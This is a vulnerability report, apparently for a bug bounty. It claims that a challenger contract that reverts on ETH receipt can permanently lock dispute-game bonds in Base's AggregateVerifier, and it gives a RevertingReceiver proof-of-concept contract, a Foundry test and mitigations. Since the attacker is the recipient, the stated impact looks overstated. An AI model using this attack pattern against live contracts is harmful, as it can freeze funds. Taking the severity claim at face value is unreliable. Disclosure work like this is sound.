# [H-01] Malicious Challenger Can Permanently Lock Dispute Game Bond Funds

## Target

https://github.com/base/contracts/tree/v8.1.0/src/multiproof

**Asset Type :** Smart Contract

## Relevant scoped file

<https://github.com/base/contracts/blob/v8.1.0/src/multiproof/AggregateVerifier.sol>

## Description

A malicious challenger contract can permanently lock dispute game bond
payouts by becoming the legitimate `bondRecipient` and reverting on ETH
receipt.

Because the protocol uses an unsafe direct ETH push-payment with no
fallback or recovery mechanism, all future payout attempts permanently
fail once a reverting contract becomes the recipient.

## Vulnerability Details

During a successful challenge flow, the protocol records the challenger
as the ZK prover:

``` solidity
proofTypeToProver[ProofType.ZK] = msg.sender;
```

During `resolve()`, the challenger-controlled address becomes the payout
recipient:

``` solidity
bondRecipient = proofTypeToProver[ProofType.ZK];
```

Payout later uses a direct ETH transfer:

``` solidity
(bool success,) = bondRecipient.call{ value: bondAmount }("");

if (!success) revert();
```

An attacker can deploy a contract that intentionally rejects ETH:

``` solidity
receive() external payable {
    revert();
}
```

and legitimately become `bondRecipient` through the normal `challenge()`
→ `resolve()` flow.

Since the protocol provides no fallback withdrawal or recovery
mechanism, all future `claimCredit()` calls permanently fail,
irreversibly freezing the dispute game bond.

## Impact Details

A malicious challenger contract can permanently lock bond payouts by
becoming the legitimate `bondRecipient` and intentionally reverting on
ETH receipt.

The protocol uses an unsafe push-payment pattern during `claimCredit()`:

``` solidity
(bool success,) = bondRecipient.call{ value: bondAmount }("");

if (!success) revert();
```

If the `bondRecipient` is a contract that rejects ETH transfers, all
payout attempts permanently fail.

Because the protocol provides:

-   no fallback withdrawal mechanism
-   no alternative recipient recovery path
-   no admin rescue mechanism
-   no pull-payment architecture

the bond becomes permanently unrecoverable.

This creates irreversible fund lock and payout denial through normal
protocol execution.

## Root Cause

The protocol assigns the challenger-controlled address as the final
payout recipient:

``` solidity
bondRecipient = proofTypeToProver[ProofType.ZK];
```

during successful challenge resolution.

However, payout later uses an unsafe direct ETH push-transfer:

``` solidity
(bool success,) = bondRecipient.call{ value: bondAmount }("");
```

without handling malicious or non-payable recipients.

If the recipient reverts on ETH receipt, the entire payout permanently
fails.

## Attack Scenario

1.  Attacker deploys a malicious contract that rejects ETH transfers.

2.  Attacker legitimately challenges a game using the malicious
    contract.

3.  Protocol records attacker as the ZK challenger.

4.  Game resolves successfully.

5.  Protocol assigns:

    ``` text
    bondRecipient = attacker
    ```

6.  `claimCredit()` attempts to transfer ETH to attacker.

7.  Attacker intentionally reverts on ETH receipt.

8.  Every future payout attempt permanently fails.

## Why This Is A Security Issue?

This issue is exploitable entirely through normal protocol execution.

The attacker :

-   does not require privileged access
-   does not require storage corruption
-   does not require governance permissions
-   becomes recipient through legitimate challenge flow

The protocol permanently loses payout liveness because it assumes all
recipients can safely receive ETH.

# Proof of Concept

``` solidity
contract RevertingReceiver {
    AggregateVerifier public immutable game;

    constructor(AggregateVerifier _game) {
        game = _game;
    }

    receive() external payable {
        revert("reject ETH");
    }

    function challengeGame(
        bytes calldata zkProof,
        uint256 intermediateIndex,
        bytes32 intermediateRoot
    ) external {
        game.challenge(
            zkProof,
            intermediateIndex,
            intermediateRoot
        );
    }
}

function testBondRecipientDoS_FundsLockedForever() public {
    currentL2BlockNumber += BLOCK_INTERVAL;

    Claim teeRootClaim = Claim.wrap(
        keccak256(
            abi.encode(currentL2BlockNumber, "tee")
        )
    );

    bytes memory teeProof = _generateProof(
        "tee-proof",
        AggregateVerifier.ProofType.TEE
    );

    AggregateVerifier game = _createAggregateVerifierGame(
        TEE_PROVER,
        teeRootClaim,
        currentL2BlockNumber,
        address(anchorStateRegistry),
        teeProof
    );

    RevertingReceiver attacker =
        new RevertingReceiver(game);

    Claim zkRootClaim = Claim.wrap(
        keccak256(
            abi.encode(currentL2BlockNumber, "zk")
        )
    );

    bytes memory zkProof = _generateProof(
        "zk-proof",
        AggregateVerifier.ProofType.ZK
    );

    uint256 intermediateIndex =
        BLOCK_INTERVAL /
        INTERMEDIATE_BLOCK_INTERVAL - 1;

    attacker.challengeGame(
        zkProof,
        intermediateIndex,
        zkRootClaim.raw()
    );

    vm.warp(block.timestamp + 7 days);

    game.resolve();

    assertEq(
        game.bondRecipient(),
        address(attacker)
    );

    game.claimCredit();

    vm.warp(
        block.timestamp +
        DELAYED_WETH_DELAY
    );

    vm.expectRevert();

    game.claimCredit();
}
```

## Recommended Mitigations

### Option 1 --- Pull Payment Pattern (Recommended)

Replace direct ETH push-transfer with a withdrawable credit model :

``` solidity
credits[recipient] += amount;
```

and allow recipients to withdraw manually.

### Option 2 --- WETH Fallback

If ETH transfer fails :

-   transfer WETH instead
-   or allow manual WETH withdrawal

### Option 3 --- Rescue Mechanism

Allow :

-   recipient replacement
-   admin recovery
-   or timeout-based withdrawal migration

### Option 4 --- Non-Reverting Transfer Wrapper

Handle failed transfers gracefully instead of permanently reverting
payout logic.

